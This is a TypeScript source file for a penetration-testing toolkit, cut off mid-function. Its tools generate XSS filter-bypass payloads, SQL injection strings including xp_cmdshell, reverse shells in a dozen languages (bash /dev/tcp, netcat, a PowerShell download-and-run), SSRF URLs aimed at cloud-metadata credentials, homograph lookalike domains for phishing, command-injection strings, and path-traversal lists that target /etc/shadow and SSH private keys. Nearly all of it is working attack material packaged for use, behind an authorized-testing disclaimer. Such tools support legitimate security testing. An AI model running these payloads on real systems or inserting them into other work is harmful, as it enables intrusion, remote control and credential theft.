/**
 * Security Toolkit - Tool definitions
 * Payload generators, cheatsheets, and security testing utilities
 * 
 * DISCLAIMER: These tools are for authorized security testing only.
 * Only use on systems you own or have explicit permission to test.
 */

import { Tool } from '@/core/types';
import { S, N, wrapTool } from '@/core/helpers';

const SEPARATOR = '\n---\n';


export const securityTools: Tool[] = [
    // =================XSS PAYLOADS=================
    {
        primaryInput: 'payload', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'xss-payload-generator',
        name: 'XSS Payload Generator',
        description: 'Generate XSS test payloads with various encodings (for authorized testing)',
        category: 'security',
        keywords: ['xss', 'payload', 'cross-site', 'scripting', 'injection', 'security', 'test'],
        recipeCompatible: false,
        inputs: [
            { name: 'payload', type: 'text', label: 'Custom Payload', placeholder: 'alert(1)', defaultValue: 'alert(1)' },
            {
                name: 'type',
                type: 'select',
                label: 'Payload Type',
                defaultValue: 'basic',
                options: [
                    { label: 'Basic Payloads', value: 'basic' },
                    { label: 'Event Handler', value: 'event' },
                    { label: 'Encoded Variants', value: 'encoded' },
                    { label: 'Filter Bypass', value: 'bypass' },
                    { label: 'All Types', value: 'all' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const payload = S(inputs.payload) || 'alert(1)';
            const type = S(inputs.type, 'basic');

            const basicPayloads = [
                `<script>${payload}</script>`,
                `<img src=x onerror="${payload}">`,
                `<svg onload="${payload}">`,
                `<body onload="${payload}">`,
                `<iframe src="javascript:${payload}">`,
                `<object data="javascript:${payload}">`,
                `<embed src="javascript:${payload}">`,
                `<math><maction actiontype="statusline#${payload}">`,
                `<input type="image" src=x onerror="${payload}">`,
                `<video src=x onerror="${payload}">`,
                `<audio src=x onerror="${payload}">`,
                `<style>@import'javascript:${payload}'</style>`,
                `<table background="javascript:${payload}">`,
                `<link rel="stylesheet" href="javascript:${payload}">`,
                `<base href="javascript:${payload}//">`,
            ];

            const eventPayloads = [
                `<div onmouseover="${payload}">hover</div>`,
                `<input onfocus="${payload}" autofocus>`,
                `<marquee onstart="${payload}">`,
                `<video><source onerror="${payload}">`,
                `<details open ontoggle="${payload}">`,
                `<select onfocus="${payload}" autofocus>`,
                `<textarea onfocus="${payload}" autofocus>`,
                `<keygen onfocus="${payload}" autofocus>`,
                `<body onpageshow="${payload}">`,
                `<body onfocus="${payload}" tabindex=1>`,
                `<frameset onload="${payload}">`,
                `<applet onload="${payload}">`,
                `<img src=x onloadstart="${payload}">`,
                `<input onblur="${payload}" autofocus><input autofocus>`,
                `<body onresize="${payload}">`,
                `<body onhashchange="${payload}">`,
                `<body onscroll="${payload}">`,
                `<form><button formaction="javascript:${payload}">click`,
                `<isindex action="javascript:${payload}">`,
                `<xss onclick="${payload}">click</xss>`,
            ];

            const encodedPayloads = [
                `<script>${payload.split('').map(c => `&#${c.charCodeAt(0)};`).join('')}</script>`,
                `<img src=x onerror="${encodeURIComponent(payload)}">`,
                `<svg onload="${btoa(payload)}"><!-- Base64 -->`,
                `\\u003cscript\\u003e${payload}\\u003c/script\\u003e`,
                `<script>${payload.split('').map(c => '\\x' + c.charCodeAt(0).toString(16).padStart(2, '0')).join('')}</script>`,
                `%3Cscript%3E${payload}%3C/script%3E`,
                `<script>\\u0061\\u006c\\u0065\\u0072\\u0074(1)</script>`,
                `<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">`,
                `<svg/onload=\\u0061lert(1)>`,
                `<script>eval(atob('${btoa(payload)}'))</script>`,
                `<img src=x onerror="eval(String.fromCharCode(97,108,101,114,116,40,49,41))">`,
                `<script>eval('\\x61\\x6c\\x65\\x72\\x74\\x28\\x31\\x29')</script>`,
                `<svg onload="&#x61;&#x6C;&#x65;&#x72;&#x74;(1)">`,
            ];

            const bypassPayloads = [
                `<ScRiPt>${payload}</sCrIpT>`,
                `<scr<script>ipt>${payload}</scr</script>ipt>`,
                `<img src="x" onerror="${payload}"//`,
                `<svg/onload="${payload}">`,
                `<img src=x onerror=${payload}>`,
                `<<script>script>${payload}<</script>/script>`,
                `<svg onload="${payload}"<!--`,
                `<script>/*<!--*/${payload}/*--></script>`,
                `<img/src=x onerror="${payload}">`,
                `<svg\tonload="${payload}">`,
                `<svg\ronload="${payload}">`,
                `<svg\nonload="${payload}">`,
                `<script>\\n${payload}\\n</script>`,
                `<img src=x:x onerror="${payload}">`,
                `<img src="x\`${payload}\`">`,
                `</title><script>${payload}</script>`,
                `</textarea><script>${payload}</script>`,
                `</style><script>${payload}</script>`,
                `<img """><script>${payload}</script>">`,
                `<a href="javascript&colon;${payload}">click</a>`,
                `<a href="java\tscript:${payload}">click</a>`,
                `<a href="java\nscript:${payload}">click</a>`,
            ];

            let output = 'XSS Payload Generator\n';
            const addSection = (title: string, payloads: string[]) => {
                output += SEPARATOR;
                output += `${title}\n`;
                output += SEPARATOR;
                payloads.forEach((p, i) => {
                    output += `${i + 1}. ${p}\n`;
                });
            };

            if (type === 'basic' || type === 'all') addSection('Basic Payloads', basicPayloads);
            if (type === 'event' || type === 'all') addSection('Event Handlers', eventPayloads);
            if (type === 'encoded' || type === 'all') addSection('Encoded Variants', encodedPayloads);
            if (type === 'bypass' || type === 'all') addSection('Filter Bypass', bypassPayloads);

            return output;
        }, { label: 'XSS Payloads' }),
    },

    // =================SQL INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'sqli-cheatsheet',
        name: 'SQL Injection Cheatsheet',
        description: 'Common SQLi payloads organized by database type (for authorized testing)',
        category: 'security',
        keywords: ['sql', 'injection', 'sqli', 'database', 'payload', 'security', 'mysql', 'postgres'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'dbType',
                type: 'select',
                label: 'Database Type',
                defaultValue: 'generic',
                options: [
                    { label: 'Generic / Unknown', value: 'generic' },
                    { label: 'MySQL', value: 'mysql' },
                    { label: 'PostgreSQL', value: 'postgres' },
                    { label: 'MSSQL', value: 'mssql' },
                    { label: 'Oracle', value: 'oracle' },
                    { label: 'SQLite', value: 'sqlite' },
                ],
            },
            {
                name: 'category',
                type: 'select',
                label: 'Payload Category',
                defaultValue: 'auth-bypass',
                options: [
                    { label: 'Authentication Bypass', value: 'auth-bypass' },
                    { label: 'Union-Based', value: 'union' },
                    { label: 'Error-Based', value: 'error' },
                    { label: 'Boolean Blind', value: 'boolean' },
                    { label: 'Time-Based Blind', value: 'time' },
                    { label: 'Comment Tricks', value: 'comments' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const dbType = S(inputs.dbType, 'generic');
            const category = S(inputs.category, 'auth-bypass');

            const payloads: Record<string, Record<string, string[]>> = {
                'auth-bypass': {
                    'generic': [
                        "' OR '1'='1",
                        "' OR '1'='1'--",
                        "' OR '1'='1'/*",
                        "admin'--",
                        "' OR 1=1--",
                        "') OR ('1'='1",
                        "' OR ''='",
                        "1' OR '1'='1",
                    ],
                    'mysql': ["' OR 1=1#", "admin'#", "' OR 1=1-- -"],
                    'mssql': ["'; EXEC xp_cmdshell('dir')--", "' OR 1=1;--"],
                    'postgres': ["'; SELECT version()--", "' OR 1=1::boolean--"],
                    'oracle': ["' OR 1=1--", "' UNION SELECT NULL FROM dual--"],
                    'sqlite': ["' OR 1=1--", "' UNION SELECT sqlite_version()--"],
                },
                'union': {
                    'generic': [
                        "' UNION SELECT NULL--",
                        "' UNION SELECT NULL,NULL--",
                        "' UNION SELECT 1,2,3--",
                        "' UNION SELECT username,password FROM users--",
                        "' UNION ALL SELECT 1,@@version--",
                    ],
                    'mysql': ["' UNION SELECT table_name FROM information_schema.tables--"],
                    'mssql': ["' UNION SELECT name FROM sysobjects--"],
                    'postgres': ["' UNION SELECT table_name FROM information_schema.tables--"],
                    'oracle': ["' UNION SELECT table_name FROM all_tables--"],
                    'sqlite': ["' UNION SELECT name FROM sqlite_master--"],
                },
                'error': {
                    'generic': [
                        "' AND 1=CONVERT(int,(SELECT @@version))--",
                        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",
                    ],
                    'mysql': ["' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"],
                    'mssql': ["' AND 1=CONVERT(int,@@version)--"],
                    'postgres': ["' AND 1=CAST(version() AS int)--"],
                    'oracle': ["' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE ROWNUM=1))--"],
                    'sqlite': ["' AND 1=ABS(-9223372036854775808)--"],
                },
                'boolean': {
                    'generic': [
                        "' AND 1=1--",
                        "' AND 1=2--",
                        "' AND SUBSTRING(@@version,1,1)='5'--",
                    ],
                    'mysql': ["' AND (SELECT SUBSTRING(table_name,1,1) FROM information_schema.tables LIMIT 1)='a'--"],
                    'mssql': ["' AND SUBSTRING((SELECT TOP 1 name FROM sysobjects),1,1)='a'--"],
                    'postgres': ["' AND SUBSTRING((SELECT version()),1,1)='P'--"],
                    'oracle': ["' AND SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1),1,1)='O'--"],
                    'sqlite': ["' AND SUBSTR((SELECT sql FROM sqlite_master LIMIT 1),1,1)='C'--"],
                },
                'time': {
                    'generic': [
                        "' AND SLEEP(5)--",
                        "'; WAITFOR DELAY '0:0:5'--",
                    ],
                    'mysql': ["' AND SLEEP(5)--", "' AND BENCHMARK(10000000,SHA1('test'))--"],
                    'mssql': ["'; WAITFOR DELAY '0:0:5'--"],
                    'postgres': ["'; SELECT pg_sleep(5)--"],
                    'oracle': ["' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)='a'--"],
                    'sqlite': ["' AND 1=randomblob(100000000)--"],
                },
                'comments': {
                    'generic': ["--", "#", "/**/", "/*!*/", "-- -", ";--"],
                    'mysql': ["#", "-- -", "/*!", "/*50000*/"],
                    'mssql': ["--", "/**/"],
                    'postgres': ["--", "/**/"],
                    'oracle': ["--", "/**/"],
                    'sqlite': ["--", "/**/"],
                },
            };

            const categoryPayloads = payloads[category] || {};
            const generic = categoryPayloads['generic'] || [];
            const specific = category !== 'generic' ? (categoryPayloads[dbType] || []) : [];

            let output = 'SQL Injection Cheatsheet\n';
            output += `Database: ${dbType.toUpperCase()}\n`;
            output += `Category: ${category}\n`;

            output += SEPARATOR;
            output += 'Generic Payloads\n';
            output += SEPARATOR;
            generic.forEach((p, i) => { output += `${i + 1}. ${p}\n`; });

            if (specific.length > 0) {
                output += SEPARATOR;
                output += `${dbType.toUpperCase()}-Specific\n`;
                output += SEPARATOR;
                specific.forEach((p, i) => { output += `${i + 1}. ${p}\n`; });
            }

            return output;
        }, { label: 'SQLi Cheatsheet' }),
    },

    // =================REVERSE SHELL GENERATOR=================
    {
        primaryInput: 'ip', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'reverse-shell-generator',
        name: 'Reverse Shell Generator',
        description: 'Generate reverse shell commands for various languages (for authorized testing)',
        category: 'security',
        keywords: ['reverse', 'shell', 'netcat', 'bash', 'python', 'powershell', 'nc', 'pentest'],
        recipeCompatible: false,
        inputs: [
            { name: 'ip', type: 'text', label: 'Listener IP', placeholder: '10.10.10.10', defaultValue: '10.10.10.10', required: true },
            { name: 'port', type: 'number', label: 'Listener Port', defaultValue: 4444, min: 1, max: 65535, required: true, validation: { required: true, type: 'number', min: 1, max: 65535 } },
            {
                name: 'type',
                type: 'select',
                label: 'Shell Type',
                defaultValue: 'all',
                options: [
                    { label: 'All Types', value: 'all' },
                    { label: 'Bash', value: 'bash' },
                    { label: 'Python', value: 'python' },
                    { label: 'Netcat', value: 'nc' },
                    { label: 'PowerShell', value: 'powershell' },
                    { label: 'PHP', value: 'php' },
                    { label: 'Ruby', value: 'ruby' },
                    { label: 'Perl', value: 'perl' },
                    { label: 'Java', value: 'java' },
                    { label: 'Node.js', value: 'nodejs' },
                    { label: 'Golang', value: 'golang' },
                    { label: 'Socat', value: 'socat' },
                    { label: 'Awk', value: 'awk' },
                    { label: 'Lua', value: 'lua' },
                    { label: 'Telnet', value: 'telnet' },
                    { label: 'OpenSSL', value: 'openssl' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const ip = S(inputs.ip);
            const port = N(inputs.port, 4444);
            const type = S(inputs.type, 'all');

            if (!ip) throw new Error('IP address is required');

            const shells: Record<string, string[]> = {
                'bash': [
                    `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
                    `bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1'`,
                    `/bin/bash -i > /dev/tcp/${ip}/${port} 0<&1 2>&1`,
                    `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`,
                    `exec 5<>/dev/tcp/${ip}/${port};cat <&5|while read line;do $line 2>&5 >&5;done`,
                ],
                'python': [
                    `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
                    `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
                    `python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/sh","-i"])'`,
                ],
                'nc': [
                    `nc -e /bin/sh ${ip} ${port}`,
                    `nc -e /bin/bash ${ip} ${port}`,
                    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
                    `nc -c sh ${ip} ${port}`,
                    `ncat ${ip} ${port} -e /bin/bash`,
                    `busybox nc ${ip} ${port} -e /bin/sh`,
                ],
                'powershell': [
                    `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
                    `powershell IEX(IWR http://${ip}:${port}/shell.ps1 -UseBasicParsing)`,
                ],
                'php': [
                    `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
                    `php -r '$sock=fsockopen("${ip}",${port});$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'`,
                ],
                'ruby': [
                    `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
                    `ruby -rsocket -e'exit if fork;c=TCPSocket.new("${ip}","${port}");loop{c.gets.chomp!;(exit!if $_=="exit");($_=\`#\{$_\}2>&1\`;c.print $_)rescue nil}'`,
                ],
                'perl': [
                    `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
                    `perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"${ip}:${port}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`,
                ],
                'java': [
                    `r = Runtime.getRuntime();p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do \\$line 2>&5 >&5; done"] as String[]);p.waitFor();`,
                ],
                'nodejs': [
                    `require('child_process').exec('nc -e /bin/sh ${ip} ${port}')`,
                    `(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var client=new net.Socket();client.connect(${port},"${ip}",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client)});})();`,
                ],
                'golang': [
                    `echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","${ip}:${port}");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go`,
                ],
                'socat': [
                    `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:${ip}:${port}`,
                    `socat tcp:${ip}:${port} exec:/bin/sh,pty,stderr,setsid,sigint,sane`,
                ],
                'awk': [
                    `awk 'BEGIN {s = "/inet/tcp/0/${ip}/${port}"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null`,
                ],
                'lua': [
                    `lua -e "require('socket');require('os');t=socket.tcp();t:connect('${ip}','${port}');os.execute('/bin/sh -i <&3 >&3 2>&3');"`,
                ],
                'telnet': [
                    `rm -f /tmp/p; mknod /tmp/p p && telnet ${ip} ${port} 0</tmp/p | /bin/sh 1>/tmp/p`,
                    `telnet ${ip} ${port} | /bin/bash | telnet ${ip} ${port + 1}`,
                ],
                'openssl': [
                    `mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ${ip}:${port} > /tmp/s; rm /tmp/s`,
                ],
            };

            let output = 'Reverse Shell Generator\n';
            output += `Target: ${ip}:${port}\n`;
            output += `Listener command: nc -lvnp ${port}\n`;

            const addShells = (name: string, list: string[]) => {
                output += SEPARATOR;
                output += `${name}\n`;
                output += SEPARATOR;
                list.forEach((s, i) => { output += `${i + 1}. ${s}\n\n`; });
            };

            if (type === 'all') {
                Object.entries(shells).forEach(([name, list]) => addShells(name.toUpperCase(), list));
            } else {
                addShells(type.toUpperCase(), shells[type] || []);
            }

            return output;
        }, { label: 'Reverse Shell' }),
    },

    // =================SSRF URL GENERATOR=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'ssrf-url-generator',
        name: 'SSRF URL Generator',
        description: 'Generate SSRF test URLs including localhost bypasses and cloud metadata (for authorized testing)',
        category: 'security',
        keywords: ['ssrf', 'server-side', 'request', 'forgery', 'localhost', 'metadata', 'aws', 'gcp'],
        recipeCompatible: false,
        inputs: [
            {
                name: 'type',
                type: 'select',
                label: 'URL Type',
                defaultValue: 'localhost',
                options: [
                    { label: 'Localhost Bypasses', value: 'localhost' },
                    { label: 'Cloud Metadata', value: 'cloud' },
                    { label: 'Internal Networks', value: 'internal' },
                    { label: 'Protocol Smuggling', value: 'protocol' },
                    { label: 'All Types', value: 'all' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const type = S(inputs.type, 'localhost');

            const localhostUrls = [
                'http://127.0.0.1',
                'http://localhost',
                'http://127.1',
                'http://0.0.0.0',
                'http://0',
                'http://[::1]',
                'http://[0:0:0:0:0:0:0:1]',
                'http://localhost.localdomain',
                'http://127.0.0.1.nip.io',
                'http://127.0.0.1.xip.io',
                'http://2130706433', // Decimal IP
                'http://0x7f000001', // Hex IP
                'http://017700000001', // Octal IP
                'http://127.0.1',
                'http://127.1.1.1',
            ];

            const cloudUrls = [
                '# AWS',
                'http://169.254.169.254/latest/meta-data/',
                'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                'http://169.254.169.254/latest/user-data/',
                'http://169.254.169.254/latest/dynamic/instance-identity/document',
                '',
                '# GCP',
                'http://metadata.google.internal/computeMetadata/v1/',
                'http://169.254.169.254/computeMetadata/v1/',
                '',
                '# Azure',
                'http://169.254.169.254/metadata/instance?api-version=2021-02-01',
                '',
                '# DigitalOcean',
                'http://169.254.169.254/metadata/v1/',
            ];

            const internalUrls = [
                'http://10.0.0.1',
                'http://172.16.0.1',
                'http://192.168.0.1',
                'http://192.168.1.1',
                'http://intranet',
                'http://internal',
                'http://corp',
            ];

            const protocolUrls = [
                'file:///etc/passwd',
                'file:///c:/windows/win.ini',
                'dict://localhost:11211/stat',
                'gopher://localhost:6379/_INFO',
                'ldap://localhost:389',
                'ftp://localhost:21',
            ];

            let output = 'SSRF URL Generator\n';

            const addSection = (title: string, urls: string[]) => {
                output += SEPARATOR;
                output += `${title}\n`;
                output += SEPARATOR;
                urls.forEach(u => { output += `${u}\n`; });
            };

            if (type === 'localhost' || type === 'all') addSection('Localhost Bypasses', localhostUrls);
            if (type === 'cloud' || type === 'all') addSection('Cloud Metadata', cloudUrls);
            if (type === 'internal' || type === 'all') addSection('Internal Networks', internalUrls);
            if (type === 'protocol' || type === 'all') addSection('Protocol Smuggling', protocolUrls);

            return output;
        }, { label: 'SSRF URLs' }),
    },

    // =================UNICODE CONFUSABLES=================
    {
        primaryInput: 'text', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'unicode-confusables',
        name: 'Unicode Confusables',
        description: 'Generate lookalike Unicode characters for homograph attacks (for awareness/testing)',
        category: 'security',
        keywords: ['unicode', 'confusables', 'homograph', 'idn', 'punycode', 'lookalike', 'phishing'],
        recipeCompatible: false,
        inputs: [
            { name: 'text', type: 'text', label: 'Input Text', placeholder: 'apple.com', required: true },
        ],
        execute: async (inputs) => wrapTool(() => {
            const text = S(inputs.text);

            const confusables: Record<string, string[]> = {
                'a': ['а', 'ɑ', 'α', 'ạ', 'ą', 'ä', 'à', 'á', 'â', 'ã'],
                'b': ['Ь', 'ḅ', 'ɓ'],
                'c': ['с', 'ϲ', 'ċ', 'ç', 'ĉ'],
                'd': ['ԁ', 'ḍ', 'ɗ'],
                'e': ['е', 'ẹ', 'ė', 'ę', 'ë', 'è', 'é', 'ê'],
                'g': ['ɡ', 'ġ', 'ǵ'],
                'h': ['һ', 'ḥ', 'ĥ'],
                'i': ['і', 'ı', 'ị', 'ì', 'í', 'î', 'ï'],
                'j': ['ј', 'ĵ'],
                'k': ['κ', 'ḳ', 'ķ'],
                'l': ['ӏ', 'ḷ', 'ł', 'ļ'],
                'm': ['ṃ', 'ḿ'],
                'n': ['ո', 'ṇ', 'ñ', 'ń'],
                'o': ['о', 'ο', 'ọ', 'ö', 'ò', 'ó', 'ô', 'õ', 'ø'],
                'p': ['р', 'ρ', 'ṗ'],
                'q': ['ԛ', 'ɋ'],
                'r': ['г', 'ṛ', 'ŕ'],
                's': ['ѕ', 'ṣ', 'ś', 'š'],
                't': ['τ', 'ṭ', 'ť'],
                'u': ['υ', 'ụ', 'ü', 'ù', 'ú', 'û'],
                'v': ['ν', 'ṿ'],
                'w': ['ԝ', 'ẉ', 'ŵ'],
                'x': ['х', 'ẋ'],
                'y': ['у', 'ý', 'ÿ', 'ŷ'],
                'z': ['ż', 'ź', 'ž'],
                '.': ['․', '。', '．'],
                '-': ['‐', '‑', '–', '—'],
            };

            let output = 'Unicode Confusables\n';
            output += `Original: ${text}\n`;

            // Generate a few random variations
            output += SEPARATOR;
            output += 'Lookalike Variants\n';
            output += SEPARATOR;

            for (let v = 0; v < 5; v++) {
                let variant = '';
                for (const char of text.toLowerCase()) {
                    const lookalikes = confusables[char];
                    if (lookalikes && Math.random() > 0.5) {
                        variant += lookalikes[Math.floor(Math.random() * lookalikes.length)];
                    } else {
                        variant += char;
                    }
                }
                output += `${v + 1}. ${variant}\n`;
            }

            output += '\nCharacter Mappings\n';
            for (const char of new Set(text.toLowerCase())) {
                const lookalikes = confusables[char];
                if (lookalikes) {
                    output += `'${char}' → ${lookalikes.slice(0, 5).join(' ')}\n`;
                }
            }

            return output;
        }, { label: 'Unicode Confusables' }),
    },

    // =================COMMAND INJECTION=================
    {
        primaryInput: 'command', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'command-injection-cheatsheet',
        name: 'Command Injection Cheatsheet',
        description: 'OS command injection payloads for Linux/Windows (for authorized testing)',
        category: 'security',
        keywords: ['command', 'injection', 'os', 'rce', 'shell', 'linux', 'windows', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'os',
                type: 'select',
                label: 'Target OS',
                defaultValue: 'linux',
                options: [
                    { label: 'Linux/Unix', value: 'linux' },
                    { label: 'Windows', value: 'windows' },
                    { label: 'Both', value: 'both' },
                ],
            },
            { name: 'command', type: 'text', label: 'Command to Inject', placeholder: 'id', defaultValue: 'id' },
        ],
        execute: async (inputs) => wrapTool(() => {
            const os = S(inputs.os, 'linux');
            const cmd = S(inputs.command) || 'id';
            const winCmd = os === 'windows' || os === 'both' ? 'whoami' : cmd;

            const linuxPayloads = [
                `; ${cmd}`,
                `| ${cmd}`,
                `|| ${cmd}`,
                `& ${cmd}`,
                `&& ${cmd}`,
                `\`${cmd}\``,
                `$(${cmd})`,
                `\n${cmd}`,
                `%0a${cmd}`,
                `%0d%0a${cmd}`,
                `{${cmd},}`,
                `$((${cmd}))`,
            ];

            const windowsPayloads = [
                `& ${winCmd}`,
                `&& ${winCmd}`,
                `| ${winCmd}`,
                `|| ${winCmd}`,
                `%0a${winCmd}`,
                `\n${winCmd}`,
                `\`${winCmd}\``,
                `$(${winCmd})`,
            ];

            let output = 'Command Injection Cheatsheet\n';

            if (os === 'linux' || os === 'both') {
                output += SEPARATOR;
                output += `Linux Payloads (command: ${cmd})\n`;
                output += SEPARATOR;
                linuxPayloads.forEach((p, i) => { output += `${i + 1}. ${p}\n`; });
            }

            if (os === 'windows' || os === 'both') {
                output += SEPARATOR;
                output += `Windows Payloads (command: ${winCmd})\n`;
                output += SEPARATOR;
                windowsPayloads.forEach((p, i) => { output += `${i + 1}. ${p}\n`; });
            }

            output += '\n' + '\n';
            output += 'Common bypass techniques:\n';
            output += '• Use URL encoding: %26 instead of &\n';
            output += '• Use whitespace alternatives: ${IFS}, $IFS, {,}\n';
            output += '• Use quotes: "c"a"t" instead of cat\n';
            output += '• Use wildcards: /b?n/c?t instead of /bin/cat';

            return output;
        }, { label: 'Cmd Injection' }),
    },

    // =================LFI / PATH TRAVERSAL=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'lfi-path-traversal',
        name: 'LFI/Path Traversal Cheatsheet',
        description: 'Local File Inclusion and path traversal payloads (for authorized testing)',
        category: 'security',
        keywords: ['lfi', 'path', 'traversal', 'directory', 'file', 'inclusion', 'dot-dot-slash'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'os',
                type: 'select',
                label: 'Target OS',
                defaultValue: 'linux',
                options: [
                    { label: 'Linux/Unix', value: 'linux' },
                    { label: 'Windows', value: 'windows' },
                    { label: 'Both', value: 'both' },
                ],
            },
            { name: 'depth', type: 'number', label: 'Traversal Depth', defaultValue: 5, min: 1, max: 15, validation: { required: true, type: 'number', min: 1, max: 15 } },
        ],
        execute: async (inputs) => wrapTool(() => {
            const os = S(inputs.os, 'linux');
            const depth = N(inputs.depth, 5);
            const dots = '../'.repeat(depth);
            const winDots = '..\\\\'.repeat(depth);

            const linuxFiles = [
                '/etc/passwd', '/etc/shadow', '/etc/group', '/etc/hosts',
                '/etc/hostname', '/etc/issue', '/etc/motd', '/etc/mysql/my.cnf',
                '/etc/apache2/apache2.conf', '/etc/nginx/nginx.conf',
                '/etc/ssh/sshd_config', '/etc/crontab', '/etc/fstab',
                '/proc/self/environ', '/proc/self/cmdline', '/proc/self/fd/0',
                '/proc/version', '/proc/net/tcp', '/proc/net/route',
                '/var/log/apache2/access.log', '/var/log/apache2/error.log',
                '/var/log/auth.log', '/var/log/syslog', '/var/log/mail.log',
                '/var/www/html/index.php', '/var/www/html/.htaccess',
                '/root/.bash_history', '/root/.ssh/id_rsa', '/root/.ssh/authorized_keys',
                '/home/user/.bash_history', '/home/user/.ssh/id_rsa',
            ];
            const windowsFiles = [
                'windows/win.ini', 'windows/system.ini', 'boot.ini',
                'windows/system32/drivers/etc/hosts', 'windows/system32/config/sam',
                'windows/repair/sam', 'windows/repair/system',
                'windows/php.ini', 'windows/my.cnf', 'windows/my.ini',
                'inetpub/wwwroot/web.config', 'inetpub/logs/logfiles',
                'program files/apache group/apache/conf/httpd.conf',
                'xampp/apache/conf/httpd.conf', 'xampp/php/php.ini',
            ];

            let output = 'LFI/Path Traversal Cheatsheet\n';

            if (os === 'linux' || os === 'both') {
                output += SEPARATOR;
                output += 'Linux Target Files\n';
                output += SEPARATOR;
                linuxFiles.slice(0, 10).forEach(f => { output += `${dots}${f}\n`; });
                output += '... and more system files\n';

                output += SEPARATOR;
                output += 'URL Encoding\n';
                output += SEPARATOR;
                output += `${dots.replace(/\.\./g, '%2e%2e').replace(/\//g, '%2f')}etc/passwd\n`;
                output += `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd\n`;
                output += `..%2f..%2f..%2fetc%2fpasswd\n`;
                output += `%2e%2e/%2e%2e/%2e%2e/etc/passwd\n`;

                output += SEPARATOR;
                output += 'Double URL Encoding\n';
                output += SEPARATOR;
                output += `..%252f..%252f..%252fetc/passwd\n`;
                output += `%252e%252e%252f%252e%252e%252fetc%252fpasswd\n`;
                output += `..%255c..%255c..%255cetc/passwd (backslash)\n`;

                output += SEPARATOR;
                output += 'Null Byte Injection\n';
                output += SEPARATOR;
                output += `../../../etc/passwd%00\n`;
                output += `../../../etc/passwd%00.jpg\n`;
                output += `../../../etc/passwd%00.php\n`;
                output += `..%00/..%00/..%00/etc/passwd\n`;

                output += SEPARATOR;
                output += 'Unicode/UTF-8 Encoding\n';
                output += SEPARATOR;
                output += `..%c0%af..%c0%afetc/passwd (overlong /)\n`;
                output += `..%c1%9c..%c1%9cetc/passwd (overlong \\)\n`;
                output += `..%c0%2f..%c0%2fetc/passwd\n`;
